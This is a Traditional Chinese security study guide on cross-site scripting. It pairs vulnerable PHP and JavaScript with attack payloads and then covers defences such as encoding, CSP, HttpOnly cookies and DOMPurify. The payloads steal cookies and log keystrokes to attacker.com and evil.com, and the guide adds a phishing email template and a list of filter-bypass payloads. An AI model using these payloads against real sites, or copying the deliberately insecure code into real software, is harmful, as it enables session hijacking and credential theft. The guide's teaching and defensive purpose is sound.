# XSS 跨站腳本攻擊實戰指南

> **版本**: v1.0  
> **最後更新**: 2026-07-26

## 📖 目錄

- [XSS 核心原理](#xss-核心原理)
- [實戰場景與 Payload](#實戰場景與-payload)
- [繞過技巧大全](#繞過技巧大全)
- [防禦完整方案](#防禦完整方案)

---

## XSS 核心原理

### 三大分類對比

```
┌────────────────────────────────────────────────────┐
│             XSS 分類與特徵對比                      │
├────────────────────────────────────────────────────┤
│                                                    │
│  Stored XSS (儲存型)                               │
│  ┌──────────────────────────────────────────────┐ │
│  │ • 儲存在資料庫                                │ │
│  │ • 所有瀏覽者都受影響                          │ │
│  │ • 危險度：⭐⭐⭐⭐⭐                          │ │
│  │ • 場景：留言板、個人資料、評論               │ │
│  └──────────────────────────────────────────────┘ │
│                                                    │
│  Reflected XSS (反射型)                            │
│  ┌──────────────────────────────────────────────┐ │
│  │ • 儲存在 URL 參數                             │ │
│  │ • 需誘騙點擊                                  │ │
│  │ • 危險度：⭐⭐⭐                             │ │
│  │ • 場景：搜尋框、錯誤訊息                     │ │
│  └──────────────────────────────────────────────┘ │
│                                                    │
│  DOM-based XSS (DOM型)                             │
│  ┌──────────────────────────────────────────────┐ │
│  │ • 純前端執行                                  │ │
│  │ • 後端無法偵測                                │ │
│  │ • 危險度：⭐⭐⭐⭐                          │ │
│  │ • 場景：SPA 路由、URL Fragment               │ │
│  └──────────────────────────────────────────────┘ │
└────────────────────────────────────────────────────┘
```

---

## 實戰場景與 Payload

### 🎯 場景 1：留言板 Stored XSS

#### 不安全的程式碼

```php
<?php
// ❌ 危險！直接輸出使用者輸入
$comment = $_POST['comment'];
$db->query("INSERT INTO comments (content) VALUES ('$comment')");

// 顯示留言
foreach ($db->query("SELECT * FROM comments") as $row) {
    echo "<div>" . $row['content'] . "</div>";
}
?>
```

#### 攻擊 Payload

```html
<!-- Payload 1: Cookie 竊取 -->
<script>
fetch('https://attacker.com/steal?c=' + document.cookie);
</script>

<!-- Payload 2: 隱蔽的圖片標籤 -->
<img src=x onerror="navigator.sendBeacon('https://attacker.com/log', document.cookie)">

<!-- Payload 3: 鍵盤記錄器 -->
<script>
document.addEventListener('keypress', e => {
    fetch('https://attacker.com/keylog?k=' + e.key);
});
</script>
```

#### 安全的防禦

```php
<?php
// ✅ 方法 1: HTML 編碼
echo "<div>" . htmlspecialchars($row['content'], ENT_QUOTES, 'UTF-8') . "</div>";

// ✅ 方法 2: 使用 Twig 模板（自動編碼）
{{ comment.content }}

// ✅ 方法 3: CSP Header
header("Content-Security-Policy: default-src 'self'; script-src 'self'");
?>
```

---

### 🎯 場景 2：搜尋框 Reflected XSS

#### 不安全的程式碼

```php
<?php
$keyword = $_GET['q'];
echo "<h2>搜尋結果：" . $keyword . "</h2>";
?>
```

#### 惡意連結

```
https://shop.com/search?q=<script>location.href='https://evil.com?c='+document.cookie</script>
```

#### 釣魚郵件範例

```
主旨：您的訂單需要確認

親愛的會員，
請點擊連結查看：https://shop.com/search?q=<script>/*惡意代碼*/</script>
```

#### 安全防禦

```php
<?php
// ✅ HTML 編碼 + 長度限制
$keyword = mb_substr($_GET['q'], 0, 50);
echo "<h2>搜尋結果：" . htmlspecialchars($keyword, ENT_QUOTES, 'UTF-8') . "</h2>";
?>
```

---

### 🎯 場景 3：DOM XSS（SPA 路由）

#### 不安全的 JavaScript

```javascript
// ❌ 危險！直接使用 innerHTML
const username = new URLSearchParams(location.search).get('user');
document.getElementById('welcome').innerHTML = `歡迎，${username}！`;
```

#### 攻擊 URL

```
https://app.com/dashboard?user=<img src=x onerror=alert(document.cookie)>
```

#### 安全防禦

```javascript
// ✅ 方法 1: 使用 textContent
document.getElementById('welcome').textContent = `歡迎，${username}！`;

// ✅ 方法 2: DOMPurify
import DOMPurify from 'dompurify';
const clean = DOMPurify.sanitize(username);
document.getElementById('welcome').innerHTML = `歡迎，${clean}！`;

// ✅ 方法 3: React (自動編碼)
function Welcome({ username }) {
  return <div>歡迎，{username}！</div>;
}
```

---

## 繞過技巧大全

### 1. 大小寫混淆

```html
<ScRiPt>alert(1)</sCrIpT>
<IMG SRC=x OnErRoR=alert(1)>
```

### 2. 編碼繞過

```html
<!-- HTML 實體編碼 -->
<img onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;" src=x>

<!-- URL 編碼 -->
%3Cscript%3Ealert(1)%3C/script%3E

<!-- Base64 -->
<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
```

### 3. 無需 `<script>` 標籤

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<details open ontoggle=alert(1)>
<iframe src="javascript:alert(1)">
```

### 4. 繞過空格過濾

```html
<img/src=x/onerror=alert(1)>
<svg/onload=alert(1)>
```

### 5. 繞過引號過濾

```html
<img src=x onerror=alert(1)>
<svg onload=alert`1`>
```

---

## 防禦完整方案

### 1. 輸出編碼對照表

| 上下文 | PHP | JavaScript | Python |
|--------|-----|------------|--------|
| HTML 內容 | `htmlspecialchars()` | `textContent` | `html.escape()` |
| HTML 屬性 | `htmlspecialchars(..., ENT_QUOTES)` | `setAttribute()` | `html.escape(quote=True)` |
| JavaScript | `json_encode()` | `JSON.stringify()` | `json.dumps()` |
| URL | `urlencode()` | `encodeURIComponent()` | `urllib.parse.quote()` |

### 2. CSP 設定範例

```php
<?php
// 最嚴格設定
header("Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'");

// 允許 CDN
header("Content-Security-Policy: script-src 'self' https://cdn.jsdelivr.net");

// 報告模式
header("Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-report");
?>
```

### 3. HttpOnly Cookie

```php
<?php
setcookie('session', $id, [
    'httponly' => true,  // JS 無法讀取
    'secure' => true,    // 僅 HTTPS
    'samesite' => 'Strict'
]);
?>
```

### 4. 檢測工具

```bash
# PHP 靜態分析
composer require --dev phpstan/phpstan
phpstan analyse src/

# 搜尋危險輸出
grep -r "echo.*\$_" .
grep -r "innerHTML" .
```

---

## 📚 參考資源

- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [PortSwigger XSS Labs](https://portswigger.net/web-security/cross-site-scripting)
- [DOMPurify](https://github.com/cure53/DOMPurify)

---

**返回**: [主筆記](../資安維運與漏洞總筆記.md) | [README](../README.md)
